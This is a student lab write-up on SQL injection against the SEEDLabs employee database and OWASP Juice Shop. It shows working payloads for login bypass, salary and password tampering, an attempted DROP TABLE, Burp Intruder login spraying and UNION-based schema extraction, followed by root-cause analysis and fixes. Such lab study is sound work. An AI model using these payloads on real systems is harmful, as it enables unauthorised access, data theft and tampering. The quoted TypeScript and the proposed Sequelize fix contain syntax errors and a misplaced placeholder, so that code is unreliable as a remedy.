# Web SQL Injection 

This report documents the laboratory activities performed for the SEEDLabs SQL Injection lab and the OWASP Juice Shop SQLi challenge .

## 1. SEEDLabs - SQL Injection Attack Lab

### 1.1 Tools and Environment
* SEEDLabs SQL Injection: Docker containers` www-10.9.0.5` and `mysql-10.9.0.6` built from `Labsetup.zip` (SEEDLabs website) 
* Docker version 29.8.2
* BURP Suite Proxy v2026.12.4
* Network configuration: port publishing maps container port `80` to `127.0.0.1:80` via `docker-compose.yml`, and `/etc/hosts` maps `127.0.0.1` to `www.seed-server.com`.

### 1.2 Task 1: Get Familiar with SQL Statement

> Print all the profile information of the employee Alice.

In order to interact with the SQL database, get a shell on the MySQL container and use the mysql program with username `root` and password `dees`.

``` 
$ docker ps
CONTAINER ID   IMAGE                   COMMAND                  CREATED          STATUS          PORTS                  NAMES
85a666b5ff46   seed-image-mysql-sqli   "docker-entrypoint.s…"   57 seconds ago   Up 56 seconds   3306/tcp, 33060/tcp    mysql-10.9.0.6
299537740b67   seed-image-www-sqli     "/bin/sh -c 'service…"   57 seconds ago   Up 56 seconds   127.0.0.1:80->80/tcp   www-10.9.0.5

$ docker exec -it 85 /bin/bash
root@85a666b5ff46:/# mysql -u root -pdees
```

After login it is possible to show all the database. 

``` sql
$ show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| sqllab_users       |
| sys                |
+--------------------+

$ use sqllab_users;
Database changed

$ show tables;
+------------------------+
| Tables_in_sqllab_users |
+------------------------+
| credential             |
+------------------------+

$ select * from credential;
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
| ID | Name  | EID   | Salary | birth | SSN      | PhoneNumber | Address | Email | NickName | Password                                 |
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
|  1 | Alice | 10000 |  20000 | 9/20  | 10211002 |             |         |       |          | fdbe918bdae83000aa54747fc95fe0470fff4976 |
|  2 | Boby  | 20000 |  30000 | 4/20  | 10213352 |             |         |       |          | b78ed97677c161c1c82c142906674ad15242b2d4 |
|  3 | Ryan  | 30000 |  50000 | 4/10  | 98993524 |             |         |       |          | a3c50276cb120637cca669eb38fb9928b017e9ef |
|  4 | Samy  | 40000 |  90000 | 1/11  | 32193525 |             |         |       |          | 995b8b8c183f349b3cab0ae7fccd39133508d2af |
|  5 | Ted   | 50000 | 110000 | 11/3  | 32111111 |             |         |       |          | 99343bff28a7bb51cb6f22cb20a618701a2c2f58 |
|  6 | Admin | 99999 | 400000 | 3/5   | 43254314 |             |         |       |          | a5bdf35a1df4ea895905f6f6618e83951a6effc0 |
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
```

`sqllab_users` contains the table `credential` that stores the personal information of every employee.

``` sql
$ select * from credential where name='Alice';
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
| ID | Name  | EID   | Salary | birth | SSN      | PhoneNumber | Address | Email | NickName | Password                                 |
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
|  1 | Alice | 10000 |  20000 | 9/20  | 10211002 |             |         |       |          | fdbe918bdae83000aa54747fc95fe0470fff4976 |
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
```

### 1.3 Task 2: SQL Injection Attack on SELECT Statement

> Log into the web application without knowing any employee’s credential.

Using the Browser integrated in BURP Suite navigate to `www.seed-server.com`.

![alt text](screen01.png)

A classic SQL injection technique uses SQL comments to comment out the rest of the query and bypass authentication.

Typing `admin' -- ` in the username field and nothing in the password field, it is possible to login as the administrator and see al the user details.

![alt text](screen02.png)

>[!NOTE]
>The username `Admin` was obtained from Task 1. In a black-box scenario, common administrative usernames would be tested.

The same task is achieved from the command line:

`$ curl 'www.seed-server.com/unsafe_home.php?username=admin%27+--+&Password= '`

Attempting to append a second SQL statement with `admin'; drop table credential -- `, failed with a syntax/execution error: 

![alt text](screen03.png)

In PHP mysqli, `$conn->query()` does not execute stacked queries by default, and MySQL client/server configurations can further restrict multi-statement execution.   

### 1.4 Task 3: SQL Injection Attack on UPDATE Statement

> After login, modify your own salary, other people’ salary, and other people’ password.

After login to Alice profile, using the SQL injection seen before with username `Alice`, the web page show the Alice Profile.

![alt text](screen04.png)

In the Edit Profile page, typing `', salary=50000 where name='Alice' -- ` in the NickName field, the salary of Alice is successful modify to 50000.

![alt text](screen05.png)

It is possible also to modify the salary of another employee, such as Boby, from the Alice's Edit Profile page with the string `',salary=1 where name='Boby' -- `

>[!NOTE]
> The username `Alice` and `Boby` was obtained from Task 1. In a black-box scenario, a list of possible usernames would be tested. 

To control that the attack has success, the `credential` table is inspected from the SQL shell in the container.

``` sql
$ select * from credential;
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
| ID | Name  | EID   | Salary | birth | SSN      | PhoneNumber | Address | Email | NickName | Password                                 |
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
|  1 | Alice | 10000 |  50000 | 9/20  | 10211002 |             |         |       |          | fdbe918bdae83000aa54747fc95fe0470fff4976 |
|  2 | Boby  | 20000 |      1 | 4/20  | 10213352 |             |         |       |          | b78ed97677c161c1c82c142906674ad15242b2d4 |
|  3 | Ryan  | 30000 |  50000 | 4/10  | 98993524 |             |         |       |          | a3c50276cb120637cca669eb38fb9928b017e9ef |
|  4 | Samy  | 40000 |  90000 | 1/11  | 32193525 |             |         |       |          | 995b8b8c183f349b3cab0ae7fccd39133508d2af |
|  5 | Ted   | 50000 |  110000 | 11/3  | 32111111 |             |         |       |          | 99343bff28a7bb51cb6f22cb20a618701a2c2f58 |
|  6 | Admin | 99999 |  400000 | 3/5   | 43254314 |             |         |       |          | a5bdf35a1df4ea895905f6f6618e83951a6effc0 |
+----+-------+-------+--------+-------+----------+-------------+---------+-------+----------+------------------------------------------+
```

From the `credential` table, in the Task 1, it is seen that passwords are stored as SHA1 hashes.

The SHA-1 digest of the candidate password `alice` (`522b276a356bdf39013dfabea2cd43e141ecc9e8`) was computed.

So writing `',password='522b276a356bdf39013dfabea2cd43e141ecc9e8' where name='Boby' -- ` in the NickName field the password of Boby's profile changed in `alice`. 

Login with `Boby` username and `alice` as password, the authentication is successful.

![alt text](screen06.png)

### 1.5 Root Causes 

Exploring the folder `Labsetup.zip`, it is found the PHP code `unsafe_home.php`, located in the `/var/www/SQL_Injection` directory, that is used to conduct user authentication.

``` php
function getDB() {
  $dbhost="10.9.0.6";
  $dbuser="seed";
  $dbpass="dees";
  $dbname="sqllab_users";

  $conn = new mysqli($dbhost, $dbuser, $dbpass, $dbname);
  if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error . "\n");
  }
  return $conn;
}

$input_uname = $_GET['username'];
$input_pwd = $_GET['Password'];
$hashed_pwd = sha1($input_pwd);

$conn = getDB();

$result = $conn->query("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name= '$input_uname' and Password= '$hashed_pwd'");
if ($result->num_rows > 0) {
  $firstrow = $result->fetch_assoc();
  $id     = $firstrow["id"];
  $name   = $firstrow["name"];
  $eid    = $firstrow["eid"];
  $salary = $firstrow["salary"];
  $ssn    = $firstrow["ssn"];
}

$conn->close();
```

The above SQL statement selects personal employee information from the credential table. 

In reference to the task 2, when the server receive the request `Get /unsafe_home.php?username=admin%27+--+&Password=`., the SQL query executed is 
```sql
SELECT id, name, eid, salary, ssn FROM credential
WHERE name= 'admin' -- and Password= '' 
```
and so the authentication successed because there is no check for the password.

To avoid this, prepare statement can be used.

The page at the URL `http://www.seed-server.com/defense/` is similar to the login page of the web application. The data typed in this page is sent to the server program `getinfo.php`, which invokes a program called `unsafe.php`. 

Inside the lab setup folder, the `unsafe.php` program is in the `image_www/Code/
defense` folder. 

The `unsafe.php` program is modifyed with preparemnt statement to avoid SQL Injection.

``` php
function getDB() {
  $dbhost="10.9.0.6";
  $dbuser="seed";
  $dbpass="dees";
  $dbname="sqllab_users";

  $conn = new mysqli($dbhost, $dbuser, $dbpass, $dbname);
  if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error . "\n");
  }
  return $conn;
}

$input_uname = $_GET['username'];
$input_pwd = $_GET['Password'];
$hashed_pwd = sha1($input_pwd);

$conn = getDB();

$ps = $conn->prepare("SELECT id, name, eid, salary, ssn
                        FROM credential
                        WHERE name= ? and Password= ?");

$ps->bind_param("ss", $input_uname, $hashed_pwd);

$ps->execute();
$ps->bind_result($bind_id,$bind_name, $bind_eid, $bind_salary, $bind_ssn);
$ps->fetch();

$conn->close();
```

After the modification, the container must be rebuilt and restarted.

Browring to the URL `http://www.seed-server.com/defense/` and typing the same string of the Task 2 as username, `admin' -- `, the page do not show the admin information because the authentication is not succesful.

![alt text](screen07.png)

## 2. OWASP Juice Shop - SQL Injection Attack Lab

### 2.1 Tools and Environment
* OWASP Juice Shop (running from Docker image) v18.0.0
* BURP Suite Proxy v2026.12.4

### 2.2 Task 1: Login Admin 

> Log in with the administrator’s user account.

**Discovery**:

1. The login form request ad email and a password
2. Look at the review of products: every review contain the email of the user
![alt text](screen08.png)
3. Looking at all the review of products of the firts page, a list of email is found: 
  - admin@juice-sh.op
  - basil@juice-sh.op
  - bender@juice-sh.op
  - stan@juice-sh.op
  - uvogin@juice-sh.op
  - jim@juice-sh.op
  - mc.safesearch@juice-sh.op

**SQLi attack**:

1. Go to the login form
2. Type `admin@juice-sh.op' -- ` in the email field
3. Typer `password` in the password fiel (any other string works)
4. The authentication as Admin is succesful

![alt text](screen09.png)

**Large attack**:

Knowing a list of users' emails it is possible to login also as other users using the Intruder module of BURP:

1. Go to the `HTTP History` tab and select the request `POST /rest/user/login`
2. Right click on it and select `Send to Intruder`
3. Move to the `Intruder` tab
4. Specify which part of the request has to be modified at each iteration: select the string `admin@juice-sh.op` in the body of the POST and click on `Add §`
5. Specify how to modify the selected part of the body at each iteration: in the `Payloads tab` set `Payload Type: Simple list` and add email found during discovery in the `Payload Configuration`
![alt text](screen10.png)
6. Specify which part of the response will be extracted and shown in the results window: on the side `Menu` on the right, click on the `Settings` tab; in the `Grep - Extract` section, click on `Add`. Selecting a portion of text in the response will create a suitable configuration automatically. Click `Ok`.
7. Click on `Start attack`
8. A window related to the attack will appear

![alt text](screen11.png)

All requests returned `HTTP 200`, and the response bodies displayed the email addresses of the authenticated users. 

### 2.3 Task 2: Extracting database schema

>Exfiltrate the entire DB schema definition via SQL Injection.

When some item is search in the search bar a `Get /rest/product/search?q=item` is sent to the server and the respose is a JSON that contain a sql response.

To use a `UNION` statement, it is needed to know the number of columns of the table `Products`.

Find the number of column using order by:
1. Search `banana` in the bar
2. Go to the `HTTP History` tab and select the request `Get /rest/product/search?q=banana`
3. Right click on it and select `Send to Intruder`
4. Move to the `Intruder` tab
5. Modify the item in the request to `Get /rest/product/search?q=banana%'))+order+by+1+--+`
6. Specify which part of the request has to be modified at each iteration: select the numeber `1` in the request and click on `Add §`
7. Specify how to modify the selected part of the body at each iteration: in the `Payloads tab` set `Payload Type: Number` and use sequential number from 1 to 20.
![alt text](screen12.png)
8. Click on `Start attack`
9. A window related to the attack will appear

![alt text](screen13.png)

Request with the number from 1 to 10 was succesful, the other not. So the table `Products` have 10 colums.

![alt text](screen14.png)

The insuccesful responses contain and error message that confirm that assumption: `SQLITE_ERROR: 1st ORDER BY term out of range - should be between 1 and 10`.

The server is based on SQLITE, so usually the databases schema is inside `sqlite_schema`, `sqlite_master`, `sqlite_temp_schema`, `sqlite_temp_master`.

1. Go to the `HTTP History` tab and select the request `Get /rest/product/search?q=banana%'))+order+by+1+--+`
2. Right click on it and select `Send to Intruder`
3. Move to the `Intruder` tab
4. Modify the item in the request to `ads'))+union+select+type,name,tbl_name,rootpage,sql,6,7,8,9,10+from+sqlite_schema+where+type='table'-- `
5. Specify which part of the request has to be modified at each iteration: select the string `sqlite_schema` in the request and click on `Add §`
6. Specify how to modify the selected part of the body at each iteration: in the `Payloads tab` set `Payload Type: Simple list` and add possible table names in the `Payload Configuration`
![alt text](screen15.png)
7. Click on `Start attack`
8. A window related to the attack will appear

![alt text](screen16.png)
![alt text](screen17.png)
All the request is successful, but only the response with `sqlite_schema` and `sqlite_master`, that have a bigger lenght, contain the information about the databases schema.

### 2.4 Root Causes 
This attack can be exploit because there is no controll on what is the input by the user and what that input can do in a SQL query.

Inspecting the function that serves a request like `Get /rest/product/search?q=banana` it is possible to individuate in the line 5 the causes of the vulnerability.

``` ts
export function searchProducts () {
  return (req: Request, res: Response, next: NextFunction) => {
    let criteria: any = req.query.q === 'undefined' ? '': req.query.q ??
    criteria  = (criteria.length <= 200) ? criteria: criteria.substring(0, 200)
    models.sequelize.query('SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name')
      .then(([products]: any) => {
        const datastring = JSON.stringify(products)
        for (let i = 0; i < products.length; i++) {
          products[i].name = req.__(products[i].name)
          products[i].description = req.__(products[i].description)
          if (typeof products[i].alternateImages === 'string') {
            products[i].alternate Images = JSON.parse(products[i].alternate Images)
          }
        }
        res.json(utils.queryResultToJson(products))
      }).catch((error: ErrorWithParent) -> {
        next(error.parent)
      })
  }
}
```
Using the built-in replacement (or binding) mechanism of Sequelize is equivalent to creating a Prepared Statement. This prevents tampering with the query syntax through malicious user input as it is "set in stone" before the criteria parameter is inserted.

So a good code can be replace line 5 with :

``` ts
models.sequelize.query('SELECT * FROM Products WHERE ((name LIKE '%:criteria%' OR description LIKE '%:criteria%') AND deletedAt IS NULL) ORDER BY name'), { replacementrs: { criteria } }
```

## Key Takeaways
**CWE-89: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection’)**

The product constructs all or part of an SQL command using externally-influenced input from an upstream component, but it does not neutralize or incorrectly neutralizes special elements that could modify the intended SQL command when it is sent to a downstream componentWithout sufficient removal or quoting of SQL syntax in user-controllable inputs, the generated SQL query can cause those inputs to be interpreted as SQL instead of ordinary user data

How to prevent:
* Input sanitization (strongly discouraged as the only line of defense)
  * Disallow special characters
  * Escape any potential input that could be used in an attack (by using backslash "\" in SQL)
* Prepared statements
  * First, the statement goes through the compilation step and is turned in a pre-compiled query, keeping a placeholder for data; then, the user input is added
  * The data will not go through the compilation step, they are plugged into the pre-compiled query, and are sent to the execution engine
* Minimize the privileges assigned to every database account in environment (including the application accounts)
* Do not run DBMS as root or system
* Replace unsalted SHA-1 with strong salted password hashing 

## References
* SEEDLabs 2.0 – Web SQL Injection Attack Lab: https://seedsecuritylabs.org/Labs_20.04/Web/Web_SQL_Injection/

* SQLite Documentation – The Schema Table: https://www.sqlite.org/schematab.html

* MITRE – CWE-89: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection').

* PHP Manual – mysqli::query, mysqli::multi_query, and Prepared Statements.

> **AI Usage**
>An AI language model (Gemini) was used to assist with proofreading, grammatical editing, and refining the academic English and structure of this report
